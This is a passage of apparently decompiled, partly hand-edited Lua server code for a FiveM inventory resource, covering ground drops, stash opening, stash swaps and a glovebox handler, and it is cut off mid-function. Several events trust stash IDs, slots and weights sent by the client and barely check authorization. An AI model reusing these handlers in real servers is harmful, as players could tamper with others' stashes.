    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.PLAYERINVENTORYNOTFOUND
    L5_2(L6_2, L7_2, L8_2)
    L5_2 = debugprint
    L6_2 = "D\196\176KKAT ENVANTER BULUNAMADI 459 SATIR"
    L5_2(L6_2)
    return
  end
  L5_2 = ServerGround
  L5_2 = L5_2[A1_2]
  if L5_2 then
    L5_2 = ServerGround
    L5_2 = L5_2[A1_2]
    L5_2 = L5_2.inventory
    if L5_2 then
      goto lbl_61
    end
  end
  L5_2 = {}
  ::lbl_61::
  L6_2 = A0_2.oldSlot
  L6_2 = L4_2[L6_2]
  L7_2 = A0_2.newSlot
  L7_2 = L5_2[L7_2]
  L8_2 = A0_2.newSlot
  if not L8_2 then
    L8_2 = FindFirstEmptySlot
    L9_2 = L5_2
    L10_2 = Config
    L10_2 = L10_2.GroundSlots
    L8_2 = L8_2(L9_2, L10_2)
    if not L8_2 then
      L9_2 = TriggerClientEvent
      L10_2 = "codem-inventory:client:notification"
      L11_2 = L2_2
      L12_2 = Locales
      L13_2 = Config
      L13_2 = L13_2.Language
      L12_2 = L12_2[L13_2]
      L12_2 = L12_2.notification
      L12_2 = L12_2.NOEMPTYSLOTAVILABLEGROUND
      L9_2(L10_2, L11_2, L12_2)
      return
    end
    L9_2 = tostring
    L10_2 = L8_2
    L9_2 = L9_2(L10_2)
    A0_2.newSlot = L9_2
  end
  if not L6_2 then
    L8_2 = TriggerClientEvent
    L9_2 = "codem-inventory:client:notification"
    L10_2 = L2_2
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.ITEMNOTFOUNDINGIVENSLOT
    L8_2(L9_2, L10_2, L11_2)
    return
  end
  if not A1_2 then
    L8_2 = GenerateGroundId
    L8_2 = L8_2()
    L9_2 = GetEntityCoords
    L10_2 = GetPlayerPed
    L11_2 = L2_2
    L10_2, L11_2, L12_2, L13_2, L14_2, L15_2 = L10_2(L11_2)
    L9_2 = L9_2(L10_2, L11_2, L12_2, L13_2, L14_2, L15_2)
    L6_2.object = nil
    L10_2 = ServerGround
    L11_2 = {}
    L12_2 = {}
    L12_2["1"] = L6_2
    L11_2.inventory = L12_2
    L11_2.coord = L9_2
    L11_2.id = L8_2
    L10_2[L8_2] = L11_2
    L6_2.slot = "1"
    L10_2 = TriggerClientEvent
    L11_2 = "codem-inventory:client:SetGroundTable"
    L12_2 = -1
    L13_2 = L8_2
    L14_2 = L9_2
    L15_2 = ServerGround
    L15_2 = L15_2[L8_2]
    L15_2 = L15_2.inventory
    L10_2(L11_2, L12_2, L13_2, L14_2, L15_2)
  elseif L7_2 then
    L8_2 = FindFirstEmptySlot
    L9_2 = L5_2
    L10_2 = Config
    L10_2 = L10_2.GroundSlots
    L8_2 = L8_2(L9_2, L10_2)
    if not L8_2 then
      L9_2 = TriggerClientEvent
      L10_2 = "codem-inventory:client:notification"
      L11_2 = L2_2
      L12_2 = Locales
      L13_2 = Config
      L13_2 = L13_2.Language
      L12_2 = L12_2[L13_2]
      L12_2 = L12_2.notification
      L12_2 = L12_2.NOEMPTYSLOTAVILABLEGROUND
      L9_2(L10_2, L11_2, L12_2)
      return
    end
    L9_2 = tostring
    L10_2 = L8_2
    L9_2 = L9_2(L10_2)
    L8_2 = L9_2
    L6_2.slot = L8_2
    L5_2[L8_2] = L6_2
    L9_2 = ServerGround
    L9_2 = L9_2[A1_2]
    L9_2.inventory = L5_2
    L9_2 = TriggerClientEvent
    L10_2 = "codem-inventory:client:SetGroundTable"
    L11_2 = -1
    L12_2 = A1_2
    L13_2 = ServerGround
    L13_2 = L13_2[A1_2]
    L13_2 = L13_2.coord
    L14_2 = L5_2
    L9_2(L10_2, L11_2, L12_2, L13_2, L14_2)
  else
    L8_2 = FindFirstEmptySlot
    L9_2 = L5_2
    L10_2 = Config
    L10_2 = L10_2.GroundSlots
    L8_2 = L8_2(L9_2, L10_2)
    if not L8_2 then
      L9_2 = TriggerClientEvent
      L10_2 = "codem-inventory:client:notification"
      L11_2 = L2_2
      L12_2 = "No empty slot available in ground inventory"
      L9_2(L10_2, L11_2, L12_2)
      return
    end
    L9_2 = tostring
    L10_2 = L8_2
    L9_2 = L9_2(L10_2)
    L8_2 = L9_2
    L6_2.slot = L8_2
    L5_2[L8_2] = L6_2
    L9_2 = ServerGround
    L9_2 = L9_2[A1_2]
    L9_2.inventory = L5_2
    L9_2 = TriggerClientEvent
    L10_2 = "codem-inventory:client:SetGroundTable"
    L11_2 = -1
    L12_2 = A1_2
    L13_2 = ServerGround
    L13_2 = L13_2[A1_2]
    L13_2 = L13_2.coord
    L14_2 = L5_2
    L9_2(L10_2, L11_2, L12_2, L13_2, L14_2)
  end
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:client:removeitemtoclientInventory"
  L10_2 = L2_2
  L11_2 = A0_2.oldSlot
  L12_2 = A0_2.oldSlot
  L12_2 = L4_2[L12_2]
  L12_2 = L12_2.amount
  L8_2(L9_2, L10_2, L11_2, L12_2)
  L8_2 = A0_2.oldSlot
  L4_2[L8_2] = nil
  L8_2 = Config
  L8_2 = L8_2.CashItem
  if L8_2 then
    L8_2 = L6_2.name
    if "cash" == L8_2 then
      L8_2 = GetItemsTotalAmount
      L9_2 = L2_2
      L10_2 = "cash"
      L8_2 = L8_2(L9_2, L10_2)
      L9_2 = GetPlayer
      L10_2 = L2_2
      L9_2 = L9_2(L10_2)
      L10_2 = Config
      L10_2 = L10_2.Framework
      if "qb" ~= L10_2 then
        L10_2 = Config
        L10_2 = L10_2.Framework
        if "oldqb" ~= L10_2 then
          goto lbl_242
        end
      end
      L10_2 = L9_2.Functions
      L10_2 = L10_2.SetMoney
      L11_2 = "cash"
      L12_2 = L8_2
      L10_2(L11_2, L12_2)
      goto lbl_251
      ::lbl_242::
      L10_2 = L9_2.setMoney
      L11_2 = tonumber
      L12_2 = L8_2
      L11_2, L12_2, L13_2, L14_2, L15_2 = L11_2(L12_2)
      L10_2(L11_2, L12_2, L13_2, L14_2, L15_2)
    end
  else
    L8_2 = SetInventory
    L9_2 = L2_2
    L8_2(L9_2)
  end
  ::lbl_251::
  L8_2 = Config
  L8_2 = L8_2.UseDiscordWebhooks
  if L8_2 then
    L8_2 = {}
    L9_2 = GetName
    L10_2 = L2_2
    L9_2 = L9_2(L10_2)
    L10_2 = "-"
    L11_2 = L2_2
    L9_2 = L9_2 .. L10_2 .. L11_2
    L8_2.playername = L9_2
    L9_2 = L6_2.label
    L8_2.itemname = L9_2
    L9_2 = L6_2.info
    if not L9_2 then
      L9_2 = nil
    end
    L8_2.info = L9_2
    L9_2 = L6_2.amount
    L8_2.amount = L9_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.INVENTORYTOGROUND
    L8_2.reason = L9_2
    L9_2 = TriggerEvent
    L10_2 = "codem-inventory:CreateLog"
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.ADDITEMGROUND
    L12_2 = "green"
    L13_2 = L8_2
    L14_2 = L2_2
    L15_2 = "drop"
    L9_2(L10_2, L11_2, L12_2, L13_2, L14_2, L15_2)
  end
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:dropanim"
  L10_2 = L2_2
  L8_2(L9_2, L10_2)
end

L1_1(L2_1, L3_1)
function L1_1()
  local L0_2, L1_2, L2_2, L3_2
  L0_2 = math
  L0_2 = L0_2.random
  L1_2 = 111111
  L2_2 = 999999
  L0_2 = L0_2(L1_2, L2_2)
  while true do
    L1_2 = ServerGround
    L1_2 = L1_2[L0_2]
    if not L1_2 then
      break
    end
    L1_2 = math
    L1_2 = L1_2.random
    L2_2 = 111111
    L3_2 = 999999
    L1_2 = L1_2(L2_2, L3_2)
    L0_2 = L1_2
  end
  return L0_2
end

GenerateGroundId = L1_1
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:openserverstash"
function L3_1(A0_2, A1_2, A2_2, A3_2, A4_2)
  local L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2
  if A2_2 then
    L5_2 = 500
    if not (A2_2 > L5_2) then
      goto lbl_7
    end
  end
  A2_2 = 500
  ::lbl_7::
  if not A3_2 then
    A3_2 = 150000
  end
  L5_2 = ServerStash
  L5_2 = L5_2[A1_2]
  L5_2 = nil ~= L5_2
  if L5_2 then
    L6_2 = ServerStash
    L6_2 = L6_2[A1_2]
    L6_2 = L6_2.inventory
    if L6_2 then
      goto lbl_25
    end
  end
  L6_2 = {}
  ::lbl_25::
  L7_2 = {}
  L7_2.inventory = L6_2
  L7_2.slot = A2_2
  L7_2.maxweight = A3_2
  L7_2.stashId = A1_2
  L7_2.label = A4_2
  if not L5_2 then
    L8_2 = ServerStash
    L9_2 = {}
    L10_2 = {}
    L9_2.inventory = L10_2
    L9_2.stashname = A1_2
    L8_2[A1_2] = L9_2
  end
  L8_2 = UpdateStashDatabase
  L9_2 = A1_2
  L10_2 = L6_2
  L8_2(L9_2, L10_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:client:openstash"
  L10_2 = A0_2
  L11_2 = L7_2
  L8_2(L9_2, L10_2, L11_2)
end

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "inventory:server:OpenInventory"
L1_1(L2_1)
L1_1 = AddEventHandler
L2_1 = "inventory:server:OpenInventory"
function L3_1(A0_2, A1_2, A2_2)
  local L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2
  if "traphouse" == A0_2 then
    L3_2 = source
    L4_2 = "STASH"
    L5_2 = A2_2.weight
    if not L5_2 then
      L5_2 = 150000
    end
    L6_2 = A2_2.slots
    if not L6_2 then
      L6_2 = 5
    end
    L7_2 = ServerStash
    L7_2 = L7_2[A1_2]
    L7_2 = nil ~= L7_2
    if L7_2 then
      L8_2 = ServerStash
      L8_2 = L8_2[A1_2]
      L8_2 = L8_2.inventory
      if L8_2 then
        goto lbl_28
      end
    end
    L8_2 = {}
    ::lbl_28::
    L9_2 = {}
    L9_2.inventory = L8_2
    L9_2.slot = L6_2
    L9_2.maxweight = L5_2
    L9_2.stashId = A1_2
    L9_2.label = L4_2
    if not L7_2 then
      L10_2 = ServerStash
      L11_2 = {}
      L12_2 = {}
      L11_2.inventory = L12_2
      L11_2.stashname = A1_2
      L10_2[A1_2] = L11_2
    end
    L10_2 = UpdateStashDatabase
    L11_2 = A1_2
    L12_2 = L8_2
    L10_2(L11_2, L12_2)
    L10_2 = TriggerClientEvent
    L11_2 = "codem-inventory:client:openstash"
    L12_2 = L3_2
    L13_2 = L9_2
    L10_2(L11_2, L12_2, L13_2)
  elseif "stash" == A0_2 then
    L3_2 = source
    L4_2 = "STASH"
    L5_2 = 60000
    L6_2 = 50
    if A2_2 then
      L7_2 = next
      L8_2 = A2_2
      L7_2 = L7_2(L8_2)
      if nil ~= L7_2 then
        L7_2 = A2_2.maxweight
        L5_2 = L7_2 or L5_2
        if not L7_2 then
          L5_2 = 60000
        end
        L7_2 = A2_2.slots
        L6_2 = L7_2 or L6_2
        if not L7_2 then
          L6_2 = 50
        end
      end
    end
    if "personelstash" == A1_2 then
      L7_2 = GetIdentifier
      L8_2 = L3_2
      L7_2 = L7_2(L8_2)
      A1_2 = L7_2
    end
    L7_2 = ServerStash
    L7_2 = L7_2[A1_2]
    L7_2 = nil ~= L7_2
    if L7_2 then
      L8_2 = ServerStash
      L8_2 = L8_2[A1_2]
      L8_2 = L8_2.inventory
      if L8_2 then
        goto lbl_97
      end
    end
    L8_2 = {}
    ::lbl_97::
    L9_2 = {}
    L9_2.inventory = L8_2
    L9_2.slot = L6_2
    L9_2.maxweight = L5_2
    L9_2.stashId = A1_2
    L9_2.label = L4_2
    if not L7_2 then
      L10_2 = ServerStash
      L11_2 = {}
      L12_2 = {}
      L11_2.inventory = L12_2
      L11_2.stashname = A1_2
      L10_2[A1_2] = L11_2
    end
    L10_2 = UpdateStashDatabase
    L11_2 = A1_2
    L12_2 = L8_2
    L10_2(L11_2, L12_2)
    L10_2 = TriggerClientEvent
    L11_2 = "codem-inventory:client:openstash"
    L12_2 = L3_2
    L13_2 = L9_2
    L10_2(L11_2, L12_2, L13_2)
  end
end

RegisterServerEvent("codem-inventory:server:openstash")
AddEventHandler("codem-inventory:server:openstash", function(stashId, slot, maxWeight, label, authorized)
  if not slot or slot > 500 then slot = 500 end
  if not maxWeight then maxWeight = 150000 end

  local src = tonumber(source)
  local keyPrefix = "CODEM"
  local randomKey1 = math.random(10000, 999999999)
  local randomKey2 = math.random(10000, 999999999)
  local key = keyPrefix .. randomKey1 .. "saas" .. randomKey2 .. "KEY"

  ServerPlayerKey[src] = key
  TriggerClientEvent("codem-inventory:client:setkey", src, key)

  if stashId == "personelstash" then
    stashId = GetIdentifier(src)
  end

  local stashExists = ServerStash[stashId] ~= nil
  local inventory = (stashExists and ServerStash[stashId].inventory) or {}

  if not authorized then
    authorized = "all"
  end

  local stashData = {
    inventory = inventory,
    slot = slot,
    maxweight = maxWeight,
    stashId = stashId,
    label = label,
    authorized = authorized
  }

  if not stashExists then
    ServerStash[stashId] = {
      inventory = {},
      stashname = stashId
    }
  end

  UpdateStashDatabase(stashId, inventory)

  TriggerClientEvent("codem-inventory:client:openstash", src, stashData)
end)

L1_1(L2_1, L3_1)

RegisterServerEvent("codem-inventory:SwapInventoryToStash")
AddEventHandler("codem-inventory:SwapInventoryToStash", function(swapData)
    local playerId = tonumber(source)
    local identifier = Identifier[playerId]

    if not identifier then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.IDENTIFIERNOTFOUND)
        return
    end

    local playerInventory = PlayerServerInventory[identifier]
    if playerInventory then
        playerInventory = PlayerServerInventory[identifier].inventory
    end
    
    if not playerInventory then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.PLAYERINVENTORYNOTFOUND)
        debugprint("DIKKAT ENVANTER BULUNAMADI 614 SATIR")
        return
    end

    local item = playerInventory[tostring(swapData.oldSlot)]
    if not item then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.ITEMNOTFOUNDINGIVENSLOT)
        return
    end

    local stashInventory = ServerStash[swapData.stashId].inventory
    if not stashInventory then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.STASHINVENTORYNOTFOUND)
        return
    end

    local weightCheck = CheckInventoryWeight(stashInventory, item.weight * item.amount, swapData.weight)
    if not weightCheck then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.NOEMPTYSLOTAVILABLESTASH)
        return
    end

    if item.type == "bag" then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.YOUCANNOTPUTABAG)
        return
    end

    if item.name == "cash" then
        TriggerClientEvent("codem-inventory:client:notification", playerId, 'Shoma Nmitavanid Cash Bezarid Dakhel Stash')
        return
    end

    local emptySlot = FindFirstEmptySlot(stashInventory, tonumber(swapData.maxslot))
    if not emptySlot then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.NOEMPTYSLOTAVILABLESTASH)
        return
    end

    if emptySlot == "nil" or emptySlot == nil then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.NOEMPTYSLOTAVILABLESTASH)
        return
    end

    if not item.unique then
        local targetSlot = stashInventory[tostring(swapData.newSlot)]
        if not targetSlot then
            stashInventory[tostring(emptySlot)] = item
            stashInventory[tostring(emptySlot)].slot = tostring(emptySlot)
        else
            local existingSlot = FindExistingItemSlot(stashInventory, item.name)
            if existingSlot then
                stashInventory[tostring(existingSlot)].amount = stashInventory[tostring(existingSlot)].amount + item.amount
            else
                stashInventory[tostring(emptySlot)] = item
                stashInventory[tostring(emptySlot)].slot = tostring(emptySlot)
            end
        end
    else
        stashInventory[tostring(emptySlot)] = item
        stashInventory[tostring(emptySlot)].slot = tostring(emptySlot)
    end

    TriggerClientEvent("codem-inventory:client:removeitemtoclientInventory", playerId, swapData.oldSlot, playerInventory[tostring(swapData.oldSlot)].amount)
    playerInventory[tostring(swapData.oldSlot)] = nil
    
    TriggerClientEvent("codem-inventory:UpdateStashItems", playerId, swapData.stashId, stashInventory)

    if Config.CashItem and item.name == "cash" then
        local totalCash = GetItemsTotalAmount(playerId, "cash")
        local player = GetPlayer(playerId)
        
        if Config.Framework == "qb" or Config.Framework == "oldqb" then
            player.Functions.SetMoney("cash", totalCash)
        else
            player.setMoney(tonumber(totalCash))
        end
    else
        SetInventory(playerId)
    end

    UpdateStashDatabase(swapData.stashId, stashInventory)

    if Config.UseDiscordWebhooks then
        local logData = {
            playername = GetName(playerId) .. "-" .. playerId,
            itemname = item.label,
            amount = item.amount,
            info = item.info or nil,
            reason = "Stash Name: " .. swapData.stashId .. " " .. Locales[Config.Language].notification.INVENTORYTOSTASH
        }
        TriggerEvent("codem-inventory:CreateLog", Locales[Config.Language].notification.ADDITEMSTASH, "green", logData, playerId, "stash")
    end
end)

L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:swapStashToInventory"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2
  L1_2 = source
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = ServerStash
  L4_2 = A0_2.stashId
  L3_2 = L3_2[L4_2]
  L3_2 = L3_2.inventory
  L4_2 = A0_2.oldSlot
  L4_2 = L3_2[L4_2]
  L5_2 = PlayerServerInventory
  L5_2 = L5_2[L2_2]
  if L5_2 then
    L5_2 = PlayerServerInventory
    L5_2 = L5_2[L2_2]
    L5_2 = L5_2.inventory
  end
  if not L5_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.PLAYERINVENTORYNOTFOUND
    L6_2(L7_2, L8_2, L9_2)
    L6_2 = debugprint
    L7_2 = "D\196\176KKAT ENVANTER BULUNAMADI 700 SATIR"
    L6_2(L7_2)
    return
  end
  if not L4_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.ITEMNOTFOUNDINGIVENSLOT
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  L6_2 = CheckInventoryWeight
  L7_2 = L5_2
  L8_2 = L4_2.weight
  L9_2 = L4_2.amount
  L8_2 = L8_2 * L9_2
  L9_2 = Config
  L9_2 = L9_2.MaxWeight
  L6_2 = L6_2(L7_2, L8_2, L9_2)
  if not L6_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.INVENTORYISFULL
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  function L6_2(A0_3, A1_3)
    local L2_3, L3_3, L4_3, L5_3, L6_3
    L2_3 = L5_2
    L2_3 = L2_3[A0_3]
    if L2_3 then
      L2_3 = L5_2
      L2_3 = L2_3[A0_3]
      L2_3 = L2_3.name
      L3_3 = A1_3.name
      if L2_3 == L3_3 then
        L2_3 = A1_3.unique
        if not L2_3 then
          L2_3 = L5_2
          L2_3 = L2_3[A0_3]
          L3_3 = L5_2
          L3_3 = L3_3[A0_3]
          L3_3 = L3_3.amount
          L4_3 = A1_3.amount
          L3_3 = L3_3 + L4_3
          L2_3.amount = L3_3
        end
      end
    else
      L2_3 = A1_3.unique
      if L2_3 then
        L2_3 = FindFirstEmptySlot
        L3_3 = L5_2
        L4_3 = Config
        L4_3 = L4_3.MaxSlots
        L2_3 = L2_3(L3_3, L4_3)
        A0_3 = L2_3
        if not A0_3 then
          L2_3 = TriggerClientEvent
          L3_3 = "codem-inventory:client:notification"
          L4_3 = L1_2
          L5_3 = Locales
          L6_3 = Config
          L6_3 = L6_3.Language
          L5_3 = L5_3[L6_3]
          L5_3 = L5_3.notification
          L5_3 = L5_3.NOEMPTYSLOTAVILABLEYOUR
          L2_3(L3_3, L4_3, L5_3)
          L2_3 = false
          return L2_3
        end
        L2_3 = tostring
        L3_3 = A0_3
        L2_3 = L2_3(L3_3)
        A0_3 = L2_3
        A1_3.slot = A0_3
        L2_3 = L5_2
        L2_3[A0_3] = A1_3
        L2_3 = L5_2
        L2_3 = L2_3[A0_3]
        L2_3.slot = A0_3
      else
        L2_3 = FindFirstEmptySlot
        L3_3 = L5_2
        L4_3 = Config
        L4_3 = L4_3.MaxSlots
        L2_3 = L2_3(L3_3, L4_3)
        A0_3 = L2_3
        if not A0_3 then
          L2_3 = TriggerClientEvent
          L3_3 = "codem-inventory:client:notification"
          L4_3 = L1_2
          L5_3 = Locales
          L6_3 = Config
          L6_3 = L6_3.Language
          L5_3 = L5_3[L6_3]
          L5_3 = L5_3.notification
          L5_3 = L5_3.NOEMPTYSLOTAVILABLEYOUR
          L2_3(L3_3, L4_3, L5_3)
          L2_3 = false
          return L2_3
        end
        L2_3 = tostring
        L3_3 = A0_3
        L2_3 = L2_3(L3_3)
        A0_3 = L2_3
        A1_3.slot = A0_3
        L2_3 = L5_2
        L2_3[A0_3] = A1_3
        L2_3 = L5_2
        L2_3 = L2_3[A0_3]
        L2_3.slot = A0_3
      end
    end
    return A0_3
  end

  L7_2 = L6_2
  L8_2 = A0_2.newSlot
  L9_2 = L4_2
  L7_2 = L7_2(L8_2, L9_2)
  if not L7_2 then
    return
  end
  L8_2 = tostring
  L9_2 = L7_2
  L8_2 = L8_2(L9_2)
  L7_2 = L8_2
  L8_2 = A0_2.oldSlot
  L3_2[L8_2] = nil
  L8_2 = Config
  L8_2 = L8_2.CashItem
  if L8_2 then
    L8_2 = L4_2.name
    if "cash" == L8_2 then
      L8_2 = AddMoney
      L9_2 = L1_2
      L10_2 = "cash"
      L11_2 = L4_2.amount
      L8_2(L9_2, L10_2, L11_2)
    end
  else
    L8_2 = SetInventory
    L9_2 = L1_2
    L8_2(L9_2)
  end
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:client:additem"
  L10_2 = L1_2
  L11_2 = L7_2
  L12_2 = L5_2[L7_2]
  L8_2(L9_2, L10_2, L11_2, L12_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:UpdateStashItems"
  L10_2 = L1_2
  L11_2 = A0_2.stashId
  L12_2 = L3_2
  L8_2(L9_2, L10_2, L11_2, L12_2)
  L8_2 = UpdateStashDatabase
  L9_2 = A0_2.stashId
  L10_2 = L3_2
  L8_2(L9_2, L10_2)
  L8_2 = SetInventory
  L9_2 = L1_2
  L8_2(L9_2)
  L8_2 = Config
  L8_2 = L8_2.UseDiscordWebhooks
  if L8_2 then
    L8_2 = {}
    L9_2 = GetName
    L10_2 = L1_2
    L9_2 = L9_2(L10_2)
    L10_2 = "-"
    L11_2 = L1_2
    L9_2 = L9_2 .. L10_2 .. L11_2
    L8_2.playername = L9_2
    L9_2 = L4_2.label
    L8_2.itemname = L9_2
    L9_2 = L4_2.amount
    L8_2.amount = L9_2
    L9_2 = L4_2.info
    if not L9_2 then
      L9_2 = nil
    end
    L8_2.info = L9_2
    L9_2 = "Stash Name: "
    L10_2 = A0_2.stashId
    L11_2 = " "
    L12_2 = Locales
    L13_2 = Config
    L13_2 = L13_2.Language
    L12_2 = L12_2[L13_2]
    L12_2 = L12_2.notification
    L12_2 = L12_2.STASHTOINVENTORY
    L9_2 = L9_2 .. L10_2 .. L11_2 .. L12_2
    L8_2.reason = L9_2
    L9_2 = TriggerEvent
    L10_2 = "codem-inventory:CreateLog"
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.ADDITEMS
    L12_2 = "green"
    L13_2 = L8_2
    L14_2 = L1_2
    L9_2(L10_2, L11_2, L12_2, L13_2, L14_2)
  end
end
L1_1(L2_1, L3_1)

RegisterServerEvent("codem-inventory:swapStashToStash", function(data)
  local sourceId = source
  
  if cooldown[sourceId] then
      return
  end
  
  cooldown[sourceId] = true
  SetTimeout(400, function()
      cooldown[sourceId] = nil
  end)
  
  local playerId = Identifier[sourceId]
  if not playerId then
      TriggerClientEvent("codem-inventory:client:notification", sourceId, Locales[Config.Language].notification.IDENTIFIERNOTFOUND)
      return
  end

  local stashId = data.stashId
  local oldSlot = tostring(data.oldSlot)
  local newSlot = tostring(data.newSlot)
  local stash = ServerStash[stashId]
  if not stash then
      TriggerClientEvent("codem-inventory:client:notification", sourceId, Locales[Config.Language].notification.STASHINVENTORYNOTFOUND)
      return
  end
  
  local inventory = stash.inventory
  local sourceItem = inventory[oldSlot]
  if not sourceItem then
      TriggerClientEvent("codem-inventory:client:notification", sourceId, Locales[Config.Language].notification.ITEMNOTFOUNDINGIVENSLOT)
      return
  end
  
  local destinationItem = inventory[newSlot]
  local shouldSwap = true

  if destinationItem then
      if sourceItem.name == destinationItem.name and not sourceItem.unique then
          shouldSwap = false
      else
          shouldSwap = true
      end
  else
      shouldSwap = false
  end
  
  if not shouldSwap then
      if destinationItem then
          destinationItem.amount = destinationItem.amount + sourceItem.amount
      else
          inventory[newSlot] = sourceItem
          inventory[newSlot].slot = newSlot
      end
      inventory[oldSlot] = nil
  else
      inventory[newSlot] = sourceItem
      inventory[oldSlot] = destinationItem
      inventory[newSlot].slot = newSlot
      inventory[oldSlot].slot = oldSlot
  end
  
  UpdateStashDatabase(stashId, inventory)
  TriggerClientEvent("codem-inventory:UpdateStashItems", sourceId, stashId, inventory)
end)

function L1_1(A0_2, A1_2)
  local L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2
  L2_2 = [[
            INSERT INTO codem_new_stash (stashname, inventory) VALUES (@stashname, @inventory) ON DUPLICATE KEY UPDATE inventory = @inventory
    ]]
  L3_2 = {}
  L3_2["@stashname"] = A0_2
  L4_2 = json
  L4_2 = L4_2.encode
  L5_2 = A1_2
  L4_2 = L4_2(L5_2)
  L3_2["@inventory"] = L4_2
  L4_2 = pcall
  function L5_2()
    local L0_3, L1_3, L2_3
    L0_3 = UpdateInventorySql
    L1_3 = L2_2
    L2_3 = L3_2
    L0_3(L1_3, L2_3)
  end

  L4_2, L5_2 = L4_2(L5_2)
  if not L4_2 then
    L6_2 = print
    L7_2 = "Error updating stash database: "
    L8_2 = L5_2
    L7_2 = L7_2 .. L8_2
    L6_2(L7_2)
  end
end
UpdateStashDatabase = L1_1

function L1_1(A0_2, A1_2)
  local L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2
  L2_2 = pairs
  L3_2 = A0_2
  L2_2, L3_2, L4_2, L5_2 = L2_2(L3_2)
  for L6_2, L7_2 in L2_2, L3_2, L4_2, L5_2 do
    L8_2 = L7_2.name
    if L8_2 == A1_2 then
      return L6_2
    end
  end
  L2_2 = nil
  return L2_2
end
FindExistingItemSlot = L1_1
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:openVehicleGlovebox"
function L3_1(A0_2, A1_2, A2_2, A3_2)
  local L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2
  L4_2 = source
  L5_2 = ServerPlayerKey
  L6_2 = "CODEM"
  L7_2 = math
  L7_2 = L7_2.random
  L8_2 = 10000
  L9_2 = 999999999
  L7_2 = L7_2(L8_2, L9_2)
  L8_2 = "saas"
  L9_2 = math
  L9_2 = L9_2.random
  L10_2 = 10000
  L11_2 = 999999999
  L9_2 = L9_2(L10_2, L11_2)
  L10_2 = "KEY"
  L6_2 = L6_2 .. L7_2 .. L8_2 .. L9_2 .. L10_2
  L5_2[L4_2] = L6_2
  L5_2 = TriggerClientEvent
  L6_2 = "codem-inventory:client:setkey"
  L7_2 = L4_2
  L8_2 = ServerPlayerKey
  L8_2 = L8_2[L4_2]
  L5_2(L6_2, L7_2, L8_2)
  if not A0_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L4_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.VEHICLEPLATENOTFOUND
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = customToLower
  L6_2 = A0_2
  L5_2 = L5_2(L6_2)
  A0_2 = L5_2
  L5_2 = GloveBoxInventory
  L5_2 = L5_2[A0_2]
  if not L5_2 then
    L5_2 = GloveBoxInventory
    L6_2 = {}
    L7_2 = {}
    L6_2.glovebox = L7_2
    L6_2.plate = A0_2
    L7_2 = A1_2 or L7_2
    if not A1_2 then
      L7_2 = 0
    end
    L6_2.maxweight = L7_2
    L7_2 = A2_2 or L7_2
